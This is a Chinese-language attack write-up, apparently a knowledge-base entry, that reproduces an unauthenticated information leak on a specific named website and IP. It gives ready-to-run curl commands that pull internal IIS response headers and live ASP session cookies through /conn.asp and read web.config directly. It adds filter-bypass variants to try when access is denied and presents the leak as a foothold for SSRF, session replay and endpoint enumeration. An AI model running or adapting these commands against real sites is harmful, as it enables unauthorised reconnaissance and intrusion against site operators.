# /conn.asp 未授权透传内部 IIS 后端响应头（完整复现）

## 0. 环境与前置
- 入口：https://<TARGET_HOST>/conn.asp
- 架构：外层 nginx/PHP（站群前置）→ 内部 Windows / IIS 10.0 / ASP
- 前置条件
  - 无需账号、Cookie、Token、任何自定义头
  - 目标 A 记录已知（本靶标 www.jsh345.com → 154.208.186.15），用 --resolve 钉住，避免 DNS/CDN 干扰
  - 必须 `curl --noproxy '*'` 直连，否则本机 mitm 代理会返回自己的错误页，造出假 200 / 假正文

## 1. 一发定性
```bash
T=https://www.jsh345.com
IP=154.208.186.15
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

curl -k -s --noproxy '*' --resolve www.jsh345.com:443:$IP -A "$UA" \
     "$T/conn.asp" -D -
```

实测回显（外层 HTTP/2 200，content-length: 237，正文即内部后端响应头转储）：
```
HTTP/2 200
cache-control: private
content-type: text
content-length: 237

HTTP/1.1 200 OK
Cache-Control: private
Content-Type: text
Server: Microsoft-IIS/10.0
Set-Cookie: ASPSESSIONIDQCTSBCAT=<REDACTED>; path=/
X-Powered-By: WAF/2.0
Date: Sun, 08 Nov 2026 22:46:31 GMT
Content-Length: 0
```

判据：正文里出现 `Server: Microsoft-IIS/10.0` + `Set-Cookie: ASPSESSIONID...` + `X-Powered-By: WAF/2.0`。

## 2. 证明是实时透传（关键差分）
```bash
curl -k -s --noproxy '*' --resolve www.jsh345.com:443:$IP -A "$UA" "$T/conn.asp?x=1"
curl -k -s --noproxy '*' --resolve www.jsh345.com:443:$IP -A "$UA" "$T/conn.asp?id=1"
```
实测：
| 请求 | ASPSESSIONIDQCTSBCAT | Date |
|---|---|---|
| /conn.asp | DEHK…（首值） | 22:46:31 |
| /conn.asp?x=1 | FEHKHNMDPGEPADJDFGGCPNJP | 22:47:08 |
| /conn.asp?id=1 | GEHKHNMDCIPPMKJHJHCLGBIK | 22:47:08 |

结论：每个不同 query 都会向后端发起一次新请求，返回新会话与当前 Date ⇒ 活的透传入口，不是静态快照。

## 3. 同 vhost 静态直读 IIS 配置
```bash
curl -k -s --noproxy '*' --resolve www.jsh345.com:443:$IP -A "$UA" "$T/web.config" -D -
```
实测：HTTP 200 / 633B / application/octet-stream / Last-Modified: Thu, 19 Mar 2020 21:00:52 GMT
正文片段：
```xml
<rule name="vivi_wanneng">
  <match url="^html/([^@]+)$"/>
  <action type="Rewrite" url="index.php?{R:1}"/>
</rule>
```
→ 泄露 CMS 重写规则与真实路由前缀。

## 4. 判定与失败排查
- 成立：上面第 1 步正文命中内部响应头，且第 2 步会话/Date 随 query 变化。
- 仅第 1 步成立、会话不变 ⇒ 静态快照型遗留文件，价值降级。
- 返回主站 HTML / 301 / 404 ⇒ Host 与 vhost 不匹配或文件已下线。
- 返回代理错误页 ⇒ 漏了 `--noproxy '*'`。
- 403 / 502 ⇒ 前置已 deny，试 `--path-as-is`、大小写、`;`、`%2e` 变体后仍全阴性则判阴性。

## 5. 价值
内部后端技术栈（IIS10 + ASP + 某 WAF 2.0）、活的 ASP 会话、CMS 路由结构一次性拿到，可作为对内 IIS 后端的 SSRF/会话回放入口，并支撑后续端点枚举。

## 6. 关联条目
- kb:legacy-config-php-dumps-internal-openresty-response-headers（同族手法，openresty/PHP 静态快照型，非本条目）